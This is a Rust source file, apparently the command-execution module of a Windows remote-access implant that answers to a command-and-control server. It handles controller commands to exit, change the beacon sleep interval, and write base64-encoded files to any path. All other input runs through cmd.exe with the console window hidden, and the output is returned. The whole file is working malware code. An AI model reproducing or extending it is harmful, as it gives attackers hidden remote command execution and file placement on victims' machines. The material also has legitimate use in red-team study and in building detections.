// exec.rs
// Dispatch incoming commands and execute shell commands via cmd.exe.
// Supported control commands:
//   DIE                                       — exit the process cleanly
//   SLEEP:<millis>                            — update beacon sleep interval
//   UPLOAD:<b64(remote_path)>:<b64(data)>     — write file to disk
// All other input is executed as a shell command via cmd.exe.

use base64::{engine::general_purpose::STANDARD as B64, Engine};
use std::io::Write;
use std::os::windows::process::CommandExt;
use std::process::Command;
use std::sync::atomic::{AtomicU32, Ordering};

const CREATE_NO_WINDOW: u32 = 0x08000000;

/// Beacon sleep interval in milliseconds set by the C2 at runtime.
/// 0 = use built-in default random range.
pub static SLEEP_MS: AtomicU32 = AtomicU32::new(0);

pub fn run(cmd: &str) -> String {
    if cmd == "DIE" {
        std::process::exit(0);
    }
    if let Some(rest) = cmd.strip_prefix("SLEEP:") {
        return handle_sleep(rest);
    }
    if let Some(rest) = cmd.strip_prefix("UPLOAD:") {
        return handle_upload(rest);
    }
    shell(cmd)
}

fn handle_sleep(arg: &str) -> String {
    match arg.trim().parse::<u32>() {
        Ok(ms) => {
            SLEEP_MS.store(ms, Ordering::Relaxed);
            format!("sleep interval updated to {}ms", ms)
        }
        Err(_) => "sleep error: invalid interval".to_string(),
    }
}

fn handle_upload(args: &str) -> String {
    // args = "<b64(remote_path)>:<b64(file_data)>"
    // Both path and data are base64-encoded so neither segment contains ':'
    let Some((b64_path, b64_data)) = args.split_once(':') else {
        return "upload error: malformed payload".to_string();
    };
    let remote_path = match B64.decode(b64_path) {
        Ok(b) => match String::from_utf8(b) {
            Ok(s)  => s,
            Err(_) => return "upload error: invalid path encoding".to_string(),
        },
        Err(e) => return format!("upload error: path decode failed: {e}"),
    };
    let data = match B64.decode(b64_data) {
        Ok(d)  => d,
        Err(e) => return format!("upload error: data decode failed: {e}"),
    };
    match std::fs::File::create(&remote_path) {
        Ok(mut f) => match f.write_all(&data) {
            Ok(_)  => format!("uploaded {} bytes to {}", data.len(), remote_path),
            Err(e) => format!("upload error: write failed: {e}"),
        },
        Err(e) => format!("upload error: could not create {}: {e}", remote_path),
    }
}

fn shell(cmd: &str) -> String {
    match Command::new("cmd")
        .args(["/c", cmd])
        .creation_flags(CREATE_NO_WINDOW)
        .output()
    {
        Ok(out) => {
            let stdout = String::from_utf8_lossy(&out.stdout);
            let stderr = String::from_utf8_lossy(&out.stderr);
            let combined = format!("{}{}", stdout, stderr).trim().to_string();
            if combined.is_empty() {
                "Output returned Null".to_string()
            } else {
                combined
            }
        }
        Err(e) => format!("Execution error: {e}"),
    }
}
